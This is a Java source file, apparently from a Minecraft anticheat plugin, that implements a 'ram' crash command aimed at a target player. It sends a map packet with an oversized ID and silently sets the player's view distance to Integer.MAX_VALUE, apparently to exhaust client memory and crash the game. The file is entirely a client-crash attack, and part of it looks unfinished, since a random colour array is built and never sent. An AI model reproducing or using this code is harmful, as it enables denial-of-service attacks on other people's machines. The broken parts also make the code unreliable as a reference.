package dev.florium.anticheat.commands.impl.crash.impl;

import com.github.retrooper.packetevents.PacketEvents;
import com.github.retrooper.packetevents.manager.player.PlayerManager;
import com.github.retrooper.packetevents.protocol.component.ComponentTypes;
import com.github.retrooper.packetevents.protocol.component.builtin.item.ItemLore;
import com.github.retrooper.packetevents.protocol.component.builtin.item.ItemMapDecorations;
import com.github.retrooper.packetevents.protocol.item.type.ItemTypes;
import com.github.retrooper.packetevents.protocol.nbt.NBTByteArray;
import com.github.retrooper.packetevents.protocol.nbt.NBTCompound;
import com.github.retrooper.packetevents.protocol.nbt.NBTList;
import com.github.retrooper.packetevents.protocol.nbt.NBTString;
import com.github.retrooper.packetevents.protocol.recipe.RecipeDisplayEntry;
import com.github.retrooper.packetevents.wrapper.play.server.*;
import org.bukkit.entity.Player;
import dev.florium.anticheat.commands.arguments.ArgumentSchema;
import dev.florium.anticheat.commands.arguments.ParsedArguments;
import dev.florium.anticheat.commands.impl.crash.ICrash;

import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.List;
import java.util.concurrent.ThreadLocalRandom;

public class RamCrash implements ICrash {
    @Override
    public ArgumentSchema arguments() {
        return ArgumentSchema.empty();
    }

    //    static byte[] colors = new byte[128 * 128];
//    static {
//        java.util.Arrays.fill(colors, (byte) 18);
//    }
    private int nextMapId = 2_000_000_000; // подальше от настоящих карт

    public void mapBomb(Player player) {
        int id = nextMapId++;
        int[] colors = new int[128 * 128];
        ThreadLocalRandom rnd = ThreadLocalRandom.current();
        for (int i = 0; i < colors.length; i++) colors[i] = rnd.nextInt(256);

        WrapperPlayServerMapData packet = new WrapperPlayServerMapData(
                id, (byte) 0, true, List.of());

        PacketEvents.getAPI().getProtocolManager().sendPacket(player, packet);
    }
    @Override
    public void process(Player target, ParsedArguments args) {
        mapBomb(target);
//        PacketEvents.getAPI().getPlayerManager().sendPacketSilently(target, new WrapperPlayServerUpdateViewDistance(1));
//        PacketEvents.getAPI().getPlayerManager().sendPacketSilently(target, new WrapperPlayServerUpdateSimulationDistance(1));
        PacketEvents.getAPI().getPlayerManager().sendPacketSilently(target, new WrapperPlayServerUpdateViewDistance(Integer.MAX_VALUE));
//        PacketEvents.getAPI().getPlayerManager().sendPacketSilently(target, new WrapperPlayServerUpdateSimulationDistance(Integer.MAX_VALUE));

    }

    @Override
    public String name() {
        return "ram";
    }
}
